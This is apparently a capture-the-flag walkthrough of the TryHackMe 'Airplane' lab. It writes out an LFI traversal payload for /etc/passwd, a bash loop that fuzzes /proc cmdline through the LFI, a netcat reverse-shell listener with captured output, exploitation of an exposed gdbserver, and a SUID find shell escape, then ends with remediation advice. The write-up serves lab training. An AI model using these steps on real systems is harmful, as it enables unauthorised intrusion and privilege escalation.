# TryHackMe: Airplane - Detailed Walkthrough

A comprehensive write-up for the **Airplane** room on TryHackMe. This lab involves initial enumeration, exploiting Local File Inclusion (LFI) via process fuzzing to discover an exposed internal service (`gdbserver`), remote code execution (RCE) to obtain initial shell access, lateral movement via SUID binary abuse, and final privilege escalation.

---

## 🛠️ Room Overview & Info

* **Target OS:** Linux (Ubuntu)
* **Target IP:** `10.10.244.135` (Dynamic)
* **Difficulty:** Medium
* **Attack Vectors:** LFI, `/proc/PID/cmdline` Fuzzing, `gdbserver` RCE, SUID Abuse (`find`), Privilege Escalation

---

## 1. Reconnaissance & Port Scanning

We begin by scanning the target machine using `nmap` to discover open ports and running services.

```bash
nmap -sC -sV 10.10.244.135
```

### Nmap Output Summary
* **Port 22/tcp:** Open — `OpenSSH 8.2p1 Ubuntu 4ubuntu0.11`
* **Port 6048/tcp:** Open — Service unknown (`x11?`)
* **Port 8000/tcp:** Open — `Werkzeug/3.0.2 Python/3.8.10` HTTP server

> **Key Observation:** The web application running on port 8000 automatically redirects to `http://airplane.thm:8000/?page=index.html`.
![SCAN](screenshots/1.png)
---

## 2. Web Enumeration & Local File Inclusion (LFI)

Navigating to `http://airplane.thm:8000/?page=index.html`, we observe a simple web page titled *"About Airplanes"*.

The URL parameter `?page=index.html` suggests a potential **Local File Inclusion (LFI)** vulnerability. 

### Testing LFI
By modifying the `page` parameter to perform directory traversal:
```text
http://airplane.thm:8000/?page=../../../../../etc/passwd
```
We can read arbitrary system files on the host system
---
![SCAN](screenshots/1.2.png)

## 3. Process Fuzzing via `/proc` & Discovering `gdbserver`

To identify hidden services or background processes running on non-standard ports (such as port `6048`), we can leverage LFI to read process information from Linux's pseudo-filesystem `/proc/[PID]/cmdline`.

We write a Bash loop to iterate through Process IDs (`1` to `1000`) and fetch their execution commands:

```bash
for i in {1..1000}; do
  echo -n "
$i"
  out=$(curl -s "http://airplane.thm:8000/?page=../../../../../proc/$i/cmdline" | sed 's/ / /g' | grep -v 'Page not found')
  if [ -n "$out" ]; then
    echo -r "
$i : $out"
  fi
done
```
![SCAN](screenshots/python_script.png)
### Script Output Analysis
The script revealed an interesting process running at **PID 533**:

```text
533 : /usr/bin/gdbserver 0.0.0.0:6048 airplane
```
![SCAN](screenshots/PID_gdb.png)
* **Target Service:** `gdbserver`
* **Bound Port:** `6048`
* **Executable Context:** `airplane`

`gdbserver` allows remote debugging and enables arbitrary command execution if misconfigured or exposed without authentication.

---

## 4. Initial Access via `gdbserver` Exploitation

With `gdbserver` listening on port `6048`, we can exploit it using `gdb` or Metasploit's `gdbserver_exec` module to obtain a reverse shell.

1. **Start a Netcat Listener on local machine:**
   ```bash
   nc -lvnp 4444
   ```

2. **Execute Reverse Shell Payload via GDB:**
   Connect to port `6048` and upload/execute a shell binary or payload targeted at the remote system.

3. **Catch Shell Connection:**
   ```text
   listening on [any] 4444 ...
   connect to [192.168.192.32] from (UNKNOWN) [10.114.147.26] 44156
   id
   uid=1001(hudson) gid=1001(hudson) groups=1001(hudson)
   ```

We have achieved Initial Access as the user **`hudson`**!

---
![SCAN](screenshots/connection_get.png)
## 5. Lateral Movement (Hudson -> Carlos)

After landing as `hudson`, we check file permissions and home directories:

```bash
ls -lah /home
```
Output:
```text
drwxr-xr-x  4 root   root   4.0K Apr 17  2024 .
drwxr-xr-x 20 root   root   4.0K Apr 17  2024 ..
drwxr-x--- 16 carlos carlos 4.0K Apr 17  2024 carlos
drwxr-xr-x 16 hudson hudson 4.0K Apr 17  2024 hudson
```

Attempting to access `/home/carlos` directly fails with `Permission denied`.
![SCAN](screenshots/permission_denied.png)
### Searching for SUID Binaries
We search for files with the SUID bit set (`-perm -4000` or `-perm -u=s`):

```bash
find / -perm -u=s 2>/dev/null
```
![SCAN](screenshots/permission_check_hudson.png)

Interesting SUID binary binary found:
```text
/usr/bin/find
```

### Abusing SUID `find` (GTFOBins)
Checking GTFOBins for `find`: if the binary has the SUID bit set and is owned by `carlos` (or root), we can spawn an elevated shell using the `-exec` flag:

```bash
/usr/bin/find . -exec /bin/sh -p \; -quit
```
![SCAN](screenshots/GTFObins_research.png)
Checking our effective user ID:
```bash
id
# Output: uid=1001(hudson) gid=1001(hudson) euid=1000(carlos) groups=1001(hudson)
```
![SCAN](screenshots/finding_SUID.png)
We now have **Effective User ID (`euid`) of `carlos`**!

---

## 6. Privilege Escalation to Root

Now as user `carlos`, we can inspect sudo privileges or explore files inside `/home/carlos` to escalate to `root`.

1. Check Sudo configuration:
   ```bash
   sudo -l
   ```
   ![SCAN](screenshots/root_privilage_escalation.png)
2. Locate and read `user.txt` and `root.txt` flags.

---

## 🛡️ Remediation & Security Recommendations

1. **Sanitize Inputs:** Validate and sanitize user-supplied input in the `page` parameter to prevent Local File Inclusion (LFI).
2. **Restrict Internal Services:** Ensure debugging tools like `gdbserver` are not exposed on public network interfaces (`0.0.0.0`). Bind them to `127.0.0.1` or restrict via firewall rules.
3. **Principle of Least Privilege:** Remove unnecessary SUID bits from standard binaries like `/usr/bin/find`.

---
*Write-up created by Nahusenai Minalu Mekonnen*
